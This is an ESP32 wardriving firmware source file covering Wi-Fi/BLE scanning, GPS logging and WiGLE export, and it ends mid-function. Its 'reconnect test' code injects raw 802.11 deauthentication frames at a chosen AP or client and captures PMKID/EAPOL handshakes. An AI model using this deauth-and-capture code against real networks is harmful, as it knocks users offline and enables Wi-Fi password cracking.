#include <Arduino.h>
#include <atomic>
#include <BLEDevice.h>
#include <BLEScan.h>
#include <BLEAdvertisedDevice.h>
#include <Preferences.h>
#include <SD.h>
#include <SPI.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_timer.h>
#include <esp_random.h>
#include <time.h>
#include <ctype.h>
#include <math.h>
#include <stdlib.h>
#include <string.h>
#if defined(FIGLICIOUS_CYD28_2USB) && defined(FIGLICIOUS_CYD28_ENABLE_BLE)
#include <esp_bt.h>
#include <esp32-hal-bt.h>
#include "cyd_ble_observations.h"
#endif
#if defined(FIGLICIOUS_CYD28)
#include "xpt2046_bitbang.h"
#endif

#include "app_state.h"
#include "version.h"
#include "board_pins.h"
#include "ui.h"
#include "gps_nmea.h"
#include "packet_capture.h"
#include "contact_store.h"
#include "sighting_history.h"
#include "pig_web.h"
#include "tattle_tale.h"
#include "active_probe_timing.h"
#if defined(FIGLICIOUS_LITTLE_PIG)
#include <Wire.h>
#include "little_pig_ui.h"
#include "button_input.h"
#include "piezo_feedback.h"
#include "ble_web_bridge.h"
#endif

namespace {

constexpr uint32_t kTouchCalMagic = 0xF16C5A21;
constexpr uint32_t kGpsBaud = 9600;
constexpr uint32_t kWifiDwellMs = 110;
constexpr uint32_t kBleScanSeconds = 3;
constexpr uint32_t kGpsFreshMs = 4000;
constexpr uint32_t kUiRefreshMs = 250;
constexpr uint32_t kLogRefreshMs = 10000;
constexpr uint32_t kSdSpiHz = 8000000;
constexpr char kExportPath[] = "/wigle-export.csv";
#if defined(FIGLICIOUS_NM_C5_CYD)
constexpr char kBoardModel[] = "NM-CYD-C5";
constexpr char kDisplayModel[] = "ST7789";
#elif defined(FIGLICIOUS_CYD28_2USB)
constexpr char kBoardModel[] = "ESP32-2432S028-2USB";
constexpr char kDisplayModel[] = "ST7789";
#elif defined(FIGLICIOUS_CYD28)
constexpr char kBoardModel[] = "ESP32-2432S028R";
constexpr char kDisplayModel[] = "ILI9341";
#else
constexpr char kBoardModel[] = "XIAO-ESP32-C5";
constexpr char kDisplayModel[] = "ST7796";
#endif

struct TouchCalibration {
  uint32_t magic = kTouchCalMagic;
  float x[3] = {0.0f, 1.0f, 0.0f};
  float y[3] = {0.0f, 0.0f, 1.0f};
};

struct RawTouch {
  uint16_t x = 0;
  uint16_t y = 0;
  uint16_t z1 = 0;
  uint16_t z2 = 0;
  bool down = false;
};

BoardPins pins;
AppState app;
WardriverUI ui;
#if defined(FIGLICIOUS_CYD28)
SPIClass displaySpi(HSPI);
#endif
#if defined(FIGLICIOUS_LITTLE_PIG)
LittlePigUI littleUi;
ButtonInput buttonInput;
PiezoFeedback piezo;
uint32_t piezoToneUntil = 0;
#endif
HardwareSerial gpsUart(1);
Preferences prefs;
BLEScan *bleScan = nullptr;
TouchCalibration touchCalibration;

char nmeaLine[128] = {};
size_t nmeaLength = 0;
bool wifiScanPending = false;
std::atomic<bool> bleResultsReady{false};
#if defined(FIGLICIOUS_CYD28_2USB) && defined(FIGLICIOUS_CYD28_ENABLE_BLE)
CydBleObservations cydBleObservations;
class CydBleCallbacks : public BLEAdvertisedDeviceCallbacks {
  void onResult(BLEAdvertisedDevice device) override {
    BLEAddress address = device.getAddress();
    cydBleObservations.observe(address.getNative(), device.getRSSI(), device.getPayload(), device.getPayloadLength());
  }
};
CydBleCallbacks cydBleCallbacks;
#endif
uint32_t bleStartedMs = 0;
uint32_t lastFixForTrip = 0;
uint32_t tripAnchorMs = 0;
double tripLatitude = 0, tripLongitude = 0;
bool tripAnchored = false;
bool touchWasDown = false;
uint32_t touchDownAt = 0;
uint16_t touchDownX = 0;
uint16_t touchDownY = 0;
uint32_t lastUiDraw = 0;
uint32_t lastLogRefresh = 0;
uint32_t lastScanRequest = 0;
uint8_t cueMode = 0;
bool holdChannelPending = false;
uint32_t holdChannelRequestedMs = 0;
ActiveProbeTiming reconnectTiming;
File reconnectLog;
int8_t priorTxPower = 0;
bool restoreTxPower = false;

bool endsWithIgnoreCase(const char *text, const char *suffix) {
  if (!text || !suffix) return false;
  const size_t n = strlen(text);
  const size_t m = strlen(suffix);
  if (m > n) return false;
  const char *tail = text + n - m;
  for (size_t i = 0; i < m; ++i) {
    if (tolower(static_cast<unsigned char>(tail[i])) !=
        tolower(static_cast<unsigned char>(suffix[i]))) return false;
  }
  return true;
}

bool privacyExcluded(const char *name) {
  return app.honorNomap &&
         (endsWithIgnoreCase(name, "_nomap") || endsWithIgnoreCase(name, "_optout"));
}

int upsertContact(ContactProtocol protocol, const char *name, const char *address,
                  int rssiDbm, uint8_t channel, WifiSecurity security) {
  if (privacyExcluded(name)) return -1;
  const int at = ContactStore::observe(app, protocol, false, name, address, "", rssiDbm, channel, security);
  if (at >= 0 && protocol == ContactProtocol::Wifi) {
    auto& contact = app.contacts[at];
    if (!name || !name[0]) contact.hiddenSsid = true;
    else if (contact.hiddenSsid) { contact.ssidResolved = true; strlcpy(contact.ssidEvidence, "scan_result", sizeof(contact.ssidEvidence)); }
  }
  return at;
}

void pollGps() {
  while (gpsUart.available()) {
    const char c = static_cast<char>(gpsUart.read());
    if (c == '\r') continue;
    if (c == '\n') {
      nmeaLine[nmeaLength] = '\0';
      GpsNmea::parse(nmeaLine, app.gps, millis());
      nmeaLength = 0;
    } else if (nmeaLength + 1 < sizeof(nmeaLine)) {
      nmeaLine[nmeaLength++] = c;
    } else {
      nmeaLength = 0;
    }
  }

  if (app.gps.receiverDetected && millis() - app.gps.lastSentenceMs > kGpsFreshMs) {
    app.gps.receiverDetected = false;
    app.gps.hasFix = false;
  }
  if (app.gps.hasFix && millis() - app.gps.lastFixMs > kGpsFreshMs) app.gps.hasFix = false;
  if (!app.gps.hasFix) tripAnchored = false;
  if (app.gps.hasFix && app.gps.lastFixMs != lastFixForTrip) {
    bool updateAnchor = !tripAnchored || !app.scanningEnabled;
    if (tripAnchored && app.scanningEnabled) {
      const double dy = (app.gps.latitude - tripLatitude) * 111195.0;
      const double dx = (app.gps.longitude - tripLongitude) * 111195.0 * cos(app.gps.latitude * 0.017453293);
      const double distance = sqrt(dx * dx + dy * dy);
      const float seconds = (app.gps.lastFixMs - tripAnchorMs) / 1000.0f;
      // Accumulate slow movement across fixes, suppress small stationary jitter.
      if (distance >= 3 && seconds > 0) {
        if (distance / seconds < 70) app.distanceMeters += distance;
        updateAnchor = true;
      }
    }
    if (updateAnchor) {
      tripLatitude = app.gps.latitude; tripLongitude = app.gps.longitude;
      tripAnchorMs = app.gps.lastFixMs;
    }
    lastFixForTrip = app.gps.lastFixMs; tripAnchored = app.scanningEnabled;
  }

  PacketCapture::publishGps(app.gps);
}

uint16_t xptRead(uint8_t command) {
#if defined(FIGLICIOUS_CYD28)
  return readXpt2046(pins.touchCs, pins.touchSck, pins.touchMosi, pins.touchMiso, command);
#else
  SPI.beginTransaction(SPISettings(2000000, MSBFIRST, SPI_MODE0));
  digitalWrite(pins.touchCs, LOW);
  SPI.transfer(command);
  const uint16_t value = static_cast<uint16_t>(SPI.transfer(0x00)) << 8;
  const uint16_t low = SPI.transfer(0x00);
  digitalWrite(pins.touchCs, HIGH);
  SPI.endTransaction();
  return ((value | low) >> 3) & 0x0FFF;
#endif
}

RawTouch readRawTouch() {
  RawTouch raw;
  raw.z1 = xptRead(0xB0);
  raw.z2 = xptRead(0xC0);
  raw.x = xptRead(0xD0);
  raw.y = xptRead(0x90);
  const int pressure = static_cast<int>(raw.z1) + 4095 - static_cast<int>(raw.z2);
  raw.down = raw.z1 > 0 && pressure > 180;
  return raw;
}

bool solve3x3(float matrix[3][4], float result[3]) {
  for (int col = 0; col < 3; ++col) {
    int pivot = col;
    for (int row = col + 1; row < 3; ++row) {
      if (fabsf(matrix[row][col]) > fabsf(matrix[pivot][col])) pivot = row;
    }
    if (fabsf(matrix[pivot][col]) < 0.00001f) return false;
    if (pivot != col) {
      for (int j = col; j < 4; ++j) {
        const float tmp = matrix[col][j];
        matrix[col][j] = matrix[pivot][j];
        matrix[pivot][j] = tmp;
      }
    }
    const float divisor = matrix[col][col];
    for (int j = col; j < 4; ++j) matrix[col][j] /= divisor;
    for (int row = 0; row < 3; ++row) {
      if (row == col) continue;
      const float factor = matrix[row][col];
      for (int j = col; j < 4; ++j) matrix[row][j] -= factor * matrix[col][j];
    }
  }
  for (int i = 0; i < 3; ++i) result[i] = matrix[i][3];
  return true;
}

bool fitAffine(const uint16_t rawX[4], const uint16_t rawY[4],
               const uint16_t targetX[4], const uint16_t targetY[4],
               TouchCalibration &calibration) {
  float normal[3][3] = {};
  float bx[3] = {};
  float by[3] = {};
  for (int i = 0; i < 4; ++i) {
    const float v[3] = {static_cast<float>(rawX[i]), static_cast<float>(rawY[i]), 1.0f};
    for (int r = 0; r < 3; ++r) {
      bx[r] += v[r] * targetX[i];
      by[r] += v[r] * targetY[i];
      for (int c = 0; c < 3; ++c) normal[r][c] += v[r] * v[c];
    }
  }
  float matrixX[3][4] = {};
  float matrixY[3][4] = {};
  for (int r = 0; r < 3; ++r) {
    for (int c = 0; c < 3; ++c) {
      matrixX[r][c] = normal[r][c];
      matrixY[r][c] = normal[r][c];
    }
    matrixX[r][3] = bx[r];
    matrixY[r][3] = by[r];
  }
  float outX[3], outY[3];
  if (!solve3x3(matrixX, outX) || !solve3x3(matrixY, outY)) return false;
  memcpy(calibration.x, outX, sizeof(outX));
  memcpy(calibration.y, outY, sizeof(outY));
  calibration.magic = kTouchCalMagic;
  return true;
}

bool loadTouchCalibration() {
  prefs.begin("wardriver", true);
  const size_t size = prefs.getBytesLength("touchcal");
  const bool valid = size == sizeof(touchCalibration) &&
                     prefs.getBytes("touchcal", &touchCalibration, sizeof(touchCalibration)) == sizeof(touchCalibration) &&
                     touchCalibration.magic == kTouchCalMagic;
  prefs.end();
  app.touchCalibrated = valid;
  return valid;
}

void saveTouchCalibration() {
  prefs.begin("wardriver", false);
  prefs.putBytes("touchcal", &touchCalibration, sizeof(touchCalibration));
  prefs.end();
  app.touchCalibrated = true;
}

bool calibrateTouch() {
  constexpr uint8_t kPoints = 4;
  const uint16_t targetX[kPoints] = {28, 452, 452, 28};
  const uint16_t targetY[kPoints] = {28, 28, 292, 292};
  uint16_t rawX[kPoints] = {};
  uint16_t rawY[kPoints] = {};

  for (uint8_t point = 0; point < kPoints; ++point) {
    ui.drawCalibrationTarget(point, kPoints, targetX[point], targetY[point]);
    uint32_t started = millis();
    while (millis() - started < 30000) {
      pollGps();
      RawTouch raw = readRawTouch();
      if (!raw.down) {
        delay(10);
        continue;
      }
      uint32_t totalX = 0, totalY = 0;
      uint8_t samples = 0;
      for (uint8_t n = 0; n < 8; ++n) {
        raw = readRawTouch();
        if (raw.down) {
          totalX += raw.x;
          totalY += raw.y;
          ++samples;
        }
        delay(8);
      }
      if (samples >= 4) {
        rawX[point] = totalX / samples;
        rawY[point] = totalY / samples;
        while (readRawTouch().down) { pollGps(); delay(10); }
        break;
      }
    }
    if (millis() - started >= 30000) return false;
  }

  if (!fitAffine(rawX, rawY, targetX, targetY, touchCalibration)) return false;
  saveTouchCalibration();
  return true;
}

bool readCalibratedTouch(uint16_t &x, uint16_t &y) {
  const RawTouch raw = readRawTouch();
  if (!raw.down) return false;
  const float xf = touchCalibration.x[0] * raw.x + touchCalibration.x[1] * raw.y + touchCalibration.x[2];
  const float yf = touchCalibration.y[0] * raw.x + touchCalibration.y[1] * raw.y + touchCalibration.y[2];
  x = static_cast<uint16_t>(constrain(static_cast<int>(lroundf(xf)), 0, 479));
  y = static_cast<uint16_t>(constrain(static_cast<int>(lroundf(yf)), 0, 319));
  return true;
}

WifiSecurity securityFromAuth(wifi_auth_mode_t auth) {
  switch (auth) {
    case WIFI_AUTH_OPEN: return WifiSecurity::Open;
    case WIFI_AUTH_WEP: return WifiSecurity::Wep;
    case WIFI_AUTH_WPA_PSK: return WifiSecurity::Wpa;
    case WIFI_AUTH_WPA2_PSK: return WifiSecurity::Wpa2;
    case WIFI_AUTH_WPA_WPA2_PSK: return WifiSecurity::Wpa2;
    case WIFI_AUTH_WPA2_WPA3_PSK: return WifiSecurity::Wpa2;
    case WIFI_AUTH_WPA3_PSK: return WifiSecurity::Wpa3;
    case WIFI_AUTH_WPA2_ENTERPRISE: return WifiSecurity::Enterprise;
    default: return WifiSecurity::Unknown;
  }
}

void notice(const char* message) {
  strlcpy(app.notice, message, sizeof(app.notice));
  app.noticeUntilMs = millis() + 3500;
}

esp_err_t setCaptureChannel(uint8_t channel) {
  if (app.webConnected) {
    uint8_t current = 0; wifi_second_chan_t secondary;
    if (esp_wifi_get_channel(&current, &secondary) != ESP_OK) return ESP_FAIL;
    return !channel || channel == current ? ESP_OK : ESP_ERR_WIFI_STATE;
  }
#if defined(FIGLICIOUS_CYD28)
  if (!channel) return ESP_OK; // Scanning selects channels again.
  return channel <= 14 ? esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE) : ESP_ERR_INVALID_ARG;
#else
  const auto band = channel ? (channel <= 14 ? WIFI_BAND_MODE_2G_ONLY : WIFI_BAND_MODE_5G_ONLY) : WIFI_BAND_MODE_AUTO;
  esp_err_t result = esp_wifi_set_band_mode(band);
  if (result == ESP_OK && channel) result = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
  return result;
#endif
}

bool parseMac(const char* text, uint8_t mac[6]) {
  if (!text || strlen(text) != 17) return false;
  for (unsigned i = 0; i < 6; ++i) {
    const char* at = text + i * 3;
    if (!isxdigit(at[0]) || !isxdigit(at[1]) || (i < 5 && at[2] != ':')) return false;
    char pair[3] = {at[0], at[1], 0};
    mac[i] = static_cast<uint8_t>(strtoul(pair, nullptr, 16));
  }
  return !(mac[0] & 1);
}

ReconnectScope scopeForStation(const char* station) {
  if (!strcmp(station, "00:00:00:00:00:00")) return ReconnectScope::Channel;
  if (!strcmp(station, "FF:FF:FF:FF:FF:FF")) return ReconnectScope::Ap;
  return ReconnectScope::Client;
}

const char* scopeName(ReconnectScope scope) {
  return scope == ReconnectScope::Channel ? "channel" : scope == ReconnectScope::Ap ? "ap" : "client";
}

void finishReconnect(const char* outcome) {
  if (!app.reconnectActive) return;
  reconnectTiming.stop();
  app.reconnectActive = false;
  app.reconnectCollectHandshake = false;
  if (restoreTxPower) {
    if (esp_wifi_set_max_tx_power(priorTxPower) != ESP_OK) outcome = "RECONNECT TEST / TX POWER RESTORE FAILED";
    restoreTxPower = false;
  }
  strlcpy(app.reconnectOutcome, outcome, sizeof(app.reconnectOutcome));
  if (reconnectLog) {
    reconnectLog.printf("%lu,finished,%s,%u,%u,%s,%s,%lu\n", (unsigned long)millis(), scopeName(app.reconnectScope), app.reconnectAttempts, app.reconnectAccepted, outcome, app.capturePath, (unsigned long)app.monitorSession);
    reconnectLog.flush(); reconnectLog.close();
  }
  notice(outcome);
}

void startReconnect() {
  if (app.reconnectActive) { finishReconnect(app.reconnectScope == ReconnectScope::Channel ? "CHANNEL WATCH STOPPED" : "RECONNECT TEST STOPPED"); return; }
  ContactObservation contact; char station[18];
  if (!ui.selectedWifiTarget(app, contact, station)) { notice("SELECT A CHANNEL / AP / CLIENT SCOPE"); return; }
  const ReconnectScope scope = scopeForStation(station);
  if (!app.monitoringActive ||
      scope != app.monitorScope || app.captureChannel != contact.channel ||
      (scope != ReconnectScope::Channel && strcasecmp(contact.address, app.monitorBssid)) ||
      (scope == ReconnectScope::Client && strcasecmp(station, app.monitorStation))) {
    notice("SELECT CHANNEL / AP / CLIENT SCOPE FIRST"); return;
  }
  const bool apWide = scope == ReconnectScope::Ap;
  if (!app.wifiReady || app.webConnected || app.webProvisioning || app.tattle.active ||
      holdChannelPending || wifiScanPending || app.bleScanInProgress ||
      !app.captureActive || app.captureWriteFailed || !app.sdAvailable ||
      app.captureChannel != contact.channel) { notice("HOLD TARGET CHANNEL / CHECK CAPTURE + WEB WIFI"); return; }
  bool recent = scope == ReconnectScope::Ap && millis() - contact.lastSeenMs <= 60000U;
  for (uint8_t i = 0; i < app.labStationCount; ++i)
    if (scope == ReconnectScope::Client && !strcasecmp(app.labStations[i].bssid, contact.address) &&
        !strcasecmp(app.labStations[i].address, station) &&
        millis() - app.labStations[i].lastSeenMs <= 60000U) recent = true;
  if (scope != ReconnectScope::Channel && !recent) { notice("AP OR CLIENT MUST BE OBSERVED IN LAST 60S"); return; }
  uint8_t ap[6], client[6];
  if (scope != ReconnectScope::Channel && (!parseMac(contact.address, ap) || (!apWide && !parseMac(station, client)))) { notice("INVALID TARGET ADDRESS"); return; }
  bool availableName = false;
  for (unsigned number = 1; number <= 99999; ++number) {
    snprintf(app.reconnectLogPath, sizeof(app.reconnectLogPath), "/reconnect-%05u.csv", number);
    if (!SD.exists(app.reconnectLogPath)) { availableName = true; break; }
  }
  if (!availableName) { notice("RECONNECT LOG NAMES EXHAUSTED"); return; }
  reconnectLog = SD.open(app.reconnectLogPath, FILE_WRITE);
  if (!reconnectLog || !reconnectLog.println("uptime_ms,event,scope,attempts,accepted,detail,capture_file,monitor_session")) {
    if (reconnectLog) reconnectLog.close();
    notice("RECONNECT LOG FAILED"); return;
  }
  if (scope != ReconnectScope::Channel) {
    if (esp_wifi_get_max_tx_power(&priorTxPower) != ESP_OK ||
        esp_wifi_set_max_tx_power(32) != ESP_OK) {
      reconnectLog.close(); notice("TX POWER CAP FAILED"); return;
    }
    restoreTxPower = true;
  }
  strlcpy(app.reconnectSsid, scope == ReconnectScope::Channel ? "" : contact.name, sizeof(app.reconnectSsid));
  strlcpy(app.reconnectBssid, scope == ReconnectScope::Channel ? "" : contact.address, sizeof(app.reconnectBssid));
  strlcpy(app.reconnectStation, scope == ReconnectScope::Client ? station : "", sizeof(app.reconnectStation));
  app.reconnectScope = scope;
  app.reconnectChannel = contact.channel;
  app.reconnectAttempts = app.reconnectAccepted = 0;
  app.reconnectCollectHandshake = true;
  app.reconnectOutcome[0] = 0;
  app.reconnectActive = true;
  reconnectTiming.begin(true, millis());
  reconnectLog.printf("%lu,started,%s,0,0,%s %s ch%u,%s,%lu\n", (unsigned long)millis(), scopeName(scope), app.reconnectBssid, app.reconnectStation, app.reconnectChannel, app.capturePath, (unsigned long)app.monitorSession);
  reconnectLog.flush();
  if (reconnectLog.getWriteError()) { finishReconnect("RECONNECT TEST LOG ERROR"); return; }
  notice(scope == ReconnectScope::Channel ? "CHANNEL RECONNECT WATCH / PASSIVE" : "RECONNECT TEST STARTED / CAPTURING");
}

void pollReconnect() {
  if (!app.reconnectActive) return;
  if (!app.captureActive || app.captureWriteFailed || !app.sdAvailable || app.captureChannel != app.reconnectChannel) {
    finishReconnect("RECONNECT TEST STOPPED / CAPTURE ERROR"); return;
  }
  const uint32_t now = millis();
  if (reconnectTiming.expired(now)) { finishReconnect(app.reconnectScope == ReconnectScope::Channel ? "CHANNEL WATCH COMPLETE / REVIEW PCAP" : "RECONNECT TEST COMPLETE / REVIEW PCAP"); return; }
  if (app.reconnectScope == ReconnectScope::Channel) return;
  if (!reconnectTiming.attemptDue(now)) return;
  uint8_t ap[6], client[6];
  const bool apWide = app.reconnectScope == ReconnectScope::Ap;
  if (!parseMac(app.reconnectBssid, ap) || (!apWide && !parseMac(app.reconnectStation, client))) {
    finishReconnect("RECONNECT TEST INVALID TARGET"); return;
  }
  if (apWide) memset(client, 0xff, sizeof(client));
  uint8_t frame[26] = {0xc0, 0x00};  // 802.11 deauthentication, reason 2.
  memcpy(frame + 4, client, 6);
  memcpy(frame + 10, ap, 6);
  memcpy(frame + 16, ap, 6);
  frame[24] = 2;
  const esp_err_t result = esp_wifi_80211_tx(WIFI_IF_STA, frame, sizeof(frame), true);
  reconnectTiming.attempted(now);
  ++app.reconnectAttempts;
  if (result == ESP_OK) ++app.reconnectAccepted;
  reconnectLog.printf("%lu,tx,%s,%u,%u,%ld,%s,%lu\n", (unsigned long)now, scopeName(app.reconnectScope), app.reconnectAttempts, app.reconnectAccepted, (long)result, app.capturePath, (unsigned long)app.monitorSession);
  reconnectLog.flush();
  if (reconnectLog.getWriteError()) { finishReconnect("RECONNECT TEST LOG ERROR"); return; }
  if (result != ESP_OK) finishReconnect("RECONNECT TX REJECTED BY RADIO");
}

void selectMonitorTarget() {
  if (app.reconnectActive) { notice("STOP THE CURRENT TEST FIRST"); return; }
  ContactObservation contact; char station[18];
  if (!ui.selectedWifiTarget(app, contact, station)) { notice("SELECT A WIFI AP WITH A KNOWN CHANNEL"); return; }
  const ReconnectScope scope = scopeForStation(station);
  const bool changed = !app.monitoringActive || app.monitorScope != scope || app.captureChannel != contact.channel ||
      (scope != ReconnectScope::Channel && strcasecmp(app.monitorBssid, contact.address)) ||
      (scope == ReconnectScope::Client && strcasecmp(app.monitorStation, station));
  if (!changed) return;
  PacketCapture::stop(app);  // finish the old target's file pair before switching
  app.monitoringActive = true;
  app.monitorScope = scope;
  strlcpy(app.monitorSsid, strcasecmp(contact.name, contact.address) ? contact.name : "", sizeof(app.monitorSsid));
  strlcpy(app.monitorBssid, scope == ReconnectScope::Channel ? "" : contact.address, sizeof(app.monitorBssid));
  strlcpy(app.monitorStation, scope == ReconnectScope::Client ? station : scope == ReconnectScope::Ap ? "FF:FF:FF:FF:FF:FF" : "", sizeof(app.monitorStation));
  ++app.monitorSession;
  app.monitorFrames = app.monitorEapol = app.monitorPmkids = 0;
  app.reconnectAttempts = app.reconnectAccepted = 0; app.reconnectOutcome[0] = 0;
  app.pmkidProbeStation[0] = 0; app.pmkidProbeFinds = 0;
  memset(app.monitorKeyFrames, 0, sizeof(app.monitorKeyFrames));
  app.monitorApEstimateAvailable = false;
  app.captureChannel = contact.channel; app.scanningEnabled = true;
  holdChannelPending = true; holdChannelRequestedMs = millis();
  if (wifiScanPending) esp_wifi_scan_stop();
  if (app.bleScanInProgress) bleScan->stop();
  notice("TARGET SELECTED / LOOKING FOR PMKID + EAPOL");
}

String csvQuoted(const char* value) {
  String result = "\"";
  for (const char* p = value; *p; ++p) {
    if (*p == '"') result += "\"";
    result += (*p == '\r' || *p == '\n') ? ' ' : *p;
  }
  return result + "\"";
}

void appendObservation(const ContactObservation &entry) {
  if (!app.sdAvailable || !app.logPath[0]) return;
  File file = SD.open(app.logPath, FILE_APPEND);
  if (!file) { app.logWriteFailed = true; app.sdAvailable = false; return; }
  String row = String(millis()) + "," + app.gps.utcDate + "," + app.gps.utcTime + "," +
      (entry.protocol == ContactProtocol::Wifi ? "Wi-Fi," : "BLE,") + csvQuoted(entry.name) + "," + entry.address +
      "," + String(entry.rssiDbm) + "," + String(entry.channel) + "," + String(static_cast<unsigned>(entry.security)) + ",";
  if (entry.hasLocation) row += String(entry.latitude, 7) + "," + String(entry.longitude, 7);
  else row += ",";
  row += ','; row += app.observerMac; row += "\n";
  app.logWriteFailed = file.print(row) != row.length();
  file.flush(); file.close();
  if (app.logWriteFailed) app.sdAvailable = false;
  if (!app.logWriteFailed) {
    if (entry.hasLocation) ++app.loggedRows; else ++app.unlocatedRows;
  }
}

void refreshSdDirectory() {
  app.sdEntryCount = 0;
  if (!app.sdAvailable) return;
  app.sdTotalBytes = SD.totalBytes();
  app.sdUsedBytes = SD.usedBytes();
  File root = SD.open("/");
  if (!root || !root.isDirectory()) return;
  File entry = root.openNextFile();
  while (entry && app.sdEntryCount < kMaxSdEntries) {
    SdEntry &out = app.sdEntries[app.sdEntryCount++];
    strlcpy(out.name, entry.name(), sizeof(out.name));
    out.isDirectory = entry.isDirectory();
    out.size = entry.isDirectory() ? 0 : entry.size();
    entry.close();
    entry = root.openNextFile();
  }
  root.close();
}

void initializeStorage() {
#if defined(FIGLICIOUS_CYD28)
  SPI.begin(pins.sdSck, pins.sdMiso, pins.sdMosi, -1);
#endif
  app.sdAvailable = SD.begin(pins.sdCs, SPI, kSdSpiHz, "/sd", 8, false);
  if (!app.sdAvailable) return;
  if (!app.logPath[0]) {
    for (uint32_t i = 1; i < 100000; ++i) {
      snprintf(app.logPath, sizeof(app.logPath), "/run-%05lu.csv", static_cast<unsigned long>(i));
      if (!SD.exists(app.logPath)) break;
      app.logPath[0] = 0;
    }
    if (app.logPath[0]) {
      File file = SD.open(app.logPath, FILE_WRITE);
      app.logWriteFailed = !file || !file.println("uptime_ms,utc_date,utc_time,protocol,name,address,rssi_dbm,channel,security,observer_latitude,observer_longitude,observer_mac");
      if (app.logWriteFailed) app.logPath[0] = 0;
      if (file) file.close();
    } else app.logWriteFailed = true;
  }
  refreshSdDirectory();
}

void exportCsv() {
  if (!app.sdAvailable) { notice("NO SD CARD / OPEN FILES TO RETRY"); return; }
  if (!app.gps.utcDate[0] || !app.gps.utcTime[0]) { notice("GPS UTC DATE REQUIRED FOR WIGLE EXPORT"); return; }
  File file = SD.open(kExportPath, FILE_WRITE);
  if (!file) { notice("EXPORT FAILED / CHECK SD CARD"); return; }
  bool ok = file.printf("WigleWifi-1.4,appRelease=1.0,model=%s,release=1.0,device=FIGlicious,display=%s,board=%s,brand=FIGlicious\n", kBoardModel, kDisplayModel, kBoardModel) > 0;
  ok = file.println("MAC,SSID,AuthMode,FirstSeen,Channel,RSSI,CurrentLatitude,CurrentLongitude,AltitudeMeters,AccuracyMeters,Type") > 0 && ok;
  uint16_t rows = 0;
  for (uint8_t i = 0; i < app.contactCount; ++i) {
    const auto& c = app.contacts[i];
    if (c.isClient || !c.hasLocation || !c.observedUtc[0] || privacyExcluded(c.name)) continue;
    const char* auth[] = {"[UNKNOWN]", "[ESS]", "[WEP][ESS]", "[WPA-PSK][ESS]", "[WPA2-PSK][ESS]", "[WPA3-SAE][ESS]", "[WPA2-EAP][ESS]"};
    // FirstSeen here is the cached row observation time, not the export time.
    String row = String(c.address) + "," + csvQuoted(c.name) + "," +
      (c.protocol == ContactProtocol::Wifi ? auth[static_cast<uint8_t>(c.security)] : "[BLE]") + "," +
      String(c.observedUtc) + "," + String(c.channel) + "," + String(c.rssiDbm) + "," +
      String(c.latitude, 7) + "," + String(c.longitude, 7) + ",,," +
      (c.protocol == ContactProtocol::Wifi ? "WIFI" : "BLE") + "\n";
    ok = file.print(row) == row.length() && ok;
    ++rows;
    pollGps();
  }
  file.flush(); file.close(); refreshSdDirectory();
  char message[64]; snprintf(message, sizeof(message), ok ? "EXPORTED %u ROWS TO /WIGLE-EXPORT.CSV" : "EXPORT WRITE FAILED / CHECK CARD", rows);
  notice(message);
}

void requestPassiveScan() {
  if (!app.labAcknowledged || !app.scanningEnabled || !app.wifiReady || app.historyLoading || PigWeb::connecting() || wifiScanPending || app.bleScanInProgress || app.captureChannel || app.reconnectActive) return;
  lastScanRequest = millis();
  const int16_t result = WiFi.scanNetworks(true, true, true, kWifiDwellMs, app.tattle.active ? app.tattle.channel : 0);
  if (result == WIFI_SCAN_FAILED) {
    app.wifiScanFailed = true;
    app.wifiScanInProgress = false;
    return;
  }
  app.wifiScanFailed = false;
  app.wifiScanInProgress = true;
  wifiScanPending = true;
  lastScanRequest = millis();
}

void processWifiResults(int16_t count) {
  for (int16_t i = 0; i < count; ++i) {
    const String ssid = WiFi.SSID(i);
    const String bssid = WiFi.BSSIDstr(i);
    const int index = upsertContact(ContactProtocol::Wifi, ssid.c_str(), bssid.c_str(),
                                    WiFi.RSSI(i), WiFi.channel(i),
                                    securityFromAuth(WiFi.encryptionType(i)));
    if (index >= 0) appendObservation(app.contacts[index]);
    pollGps();
  }
}

void startBleScan() {
#if defined(FIGLICIOUS_CYD28_2USB) && !defined(FIGLICIOUS_CYD28_ENABLE_BLE)
  return;
#else
  if (!bleScan || !app.scanningEnabled || !app.labAcknowledged || app.captureChannel || app.reconnectActive || app.tattle.active) return;
#if defined(FIGLICIOUS_LITTLE_PIG)
  if (app.bluetoothEnabled) return;
#endif
  bleResultsReady.store(false);
#if defined(FIGLICIOUS_CYD28_2USB)
  cydBleObservations.clear();
#endif
  app.bleScanInProgress = true;
  bleStartedMs = millis();
  app.bleScanFailed = !bleScan->start(kBleScanSeconds, [](BLEScanResults) {
    // BLE task only signals completion. UI, GPS and SD stay on the main task.
    bleResultsReady.store(true, std::memory_order_release);
  }, false);
  if (app.bleScanFailed) app.bleScanInProgress = false;
#endif
}

void pollBleScan() {
#if defined(FIGLICIOUS_CYD28_2USB) && !defined(FIGLICIOUS_CYD28_ENABLE_BLE)
  return;
#else
  if (!app.bleScanInProgress) return;
  if (!bleResultsReady.exchange(false, std::memory_order_acquire)) {
    if (millis() - bleStartedMs > 12000) {
      bleScan->stop();
      app.bleScanFailed = true;
      // stop() delivers the completion callback on successful cancellation.
    }
    return;
  }
#if defined(FIGLICIOUS_CYD28_2USB)
  if (app.scanningEnabled) for (size_t i = 0; i < cydBleObservations.size(); ++i) {
    const auto& device = cydBleObservations[i];
    char address[18];
    snprintf(address, sizeof(address), "%02x:%02x:%02x:%02x:%02x:%02x",
             device.address[0], device.address[1], device.address[2],
             device.address[3], device.address[4], device.address[5]);
    const int index = upsertContact(ContactProtocol::Ble, device.name, address, device.rssi, 0, WifiSecurity::Unknown);
    if (index >= 0) appendObservation(app.contacts[index]);
    pollGps();
  }
  if (cydBleObservations.dropped())
    Serial.printf("BLE scan capacity reached; %lu advertisements omitted\n",
                  static_cast<unsigned long>(cydBleObservations.dropped()));
#else
  BLEScanResults* results = bleScan->getResults();
  if (results && app.scanningEnabled) for (int i = 0; i < results->getCount(); ++i) {
    auto device = results->getDevice(i);
    const String address = device.getAddress().toString(), name = device.getName();
    const int index = upsertContact(ContactProtocol::Ble, name.c_str(), address.c_str(), device.getRSSI(), 0, WifiSecurity::Unknown);
    if (index >= 0) appendObservation(app.contacts[index]);
    pollGps();
  }
#endif
  bleScan->clearResults();
  app.bleScanInProgress = false;
  lastScanRequest = millis();
#endif
}

void pollWifiScan() {
  if (!wifiScanPending) return;
  const int16_t result = WiFi.scanComplete();
